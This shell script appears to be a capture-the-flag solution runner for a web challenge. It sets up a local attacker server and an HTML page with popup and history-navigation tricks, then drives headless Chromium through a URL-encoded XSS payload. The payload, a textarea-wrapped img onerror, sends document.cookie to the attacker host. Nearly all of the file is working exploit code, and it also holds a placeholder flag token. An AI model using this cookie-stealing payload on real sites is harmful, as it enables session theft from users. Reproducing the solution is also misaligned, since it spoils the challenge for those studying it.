set -e
export HOME=/tmp NODE_PATH=/opt/webtest/node_modules
mkdir -p /tmp/app && cd /tmp/app
tar xzf "$OLDPWD"/*.tar.gz
WEB=$(dirname $(find /tmp/app -path '*web/index.js' | head -1))
ln -sf /opt/webtest/node_modules "$WEB/node_modules"
(cd "$WEB" && node index.js > /tmp/web.log 2>&1 &)
cat > /tmp/p.html <<'HTML'
<!doctype html><script>
const APP="http://localhost:3001/?content=%3Ctextarea%20id%3D%22input%22%3E%26lt%3Bimg%20src%3Dx%20onerror%3D%22location%3D%27http%3A%2F%2F127.0.0.1%3A4000%2Fhit%3Fc%3D%27%2BencodeURIComponent%28document.cookie%29%22%26gt%3B%3C%2Ftextarea%3E";
if (window.name==='p') {
  setTimeout(()=>{ opener.location = location.href.split('#')[0] + '#back'; window.close(); }, 2000);
} else if (location.hash==='#back') {
  setTimeout(()=>history.back(), 500);
} else {
  open(location.href.split('#')[0], 'p');
  setTimeout(()=>{ location = APP; }, 300);
}
</script>
HTML
cat > /tmp/atk.js <<'JS'
const http=require('http'),fs=require('fs');
http.createServer((q,r)=>{console.log('REQ',q.url);r.setHeader('content-type','text/html');r.end(q.url.startsWith('/hit')?'got':fs.readFileSync('/tmp/p.html'))}).listen(4000,'127.0.0.1');
JS
node /tmp/atk.js > /tmp/atk.log 2>&1 &
sleep 2
cat > /tmp/t.js <<'JS'
const puppeteer=require('puppeteer-core');
const sleep=ms=>new Promise(r=>setTimeout(r,ms));
(async()=>{
 for (const single of [true,false]) {
  const args=['--no-sandbox','--disable-dev-shm-usage','--disable-gpu','--user-data-dir=/tmp/ud'+single];
  if(single) args.push('--no-zygote','--single-process');
  let b;
  try { b=await puppeteer.launch({executablePath:'/usr/bin/chromium',headless:'new',pipe:true,args}); } catch(e){ console.log('launch fail single='+single, e.message.slice(0,200)); continue; }
  const p=await b.newPage();
  await p.setCookie({name:'FLAG',value:'⟦answer:alpacahack-daily-b-side-2026-11/files/spinnin/run2.sh#1⟧',domain:'localhost',path:'/'});
  await p.goto('http://127.0.0.1:4000/p.html',{timeout:5000,waitUntil:'domcontentloaded'});
  await sleep(5000);
  for(const pg of await b.pages()) console.log('single='+single,'page',pg.url().slice(0,70));
  await b.close();
 }
})().catch(e=>{console.error('ERR',e);process.exit(1)});
JS
node /tmp/t.js
sleep 1; echo ---ATK; cat /tmp/atk.log
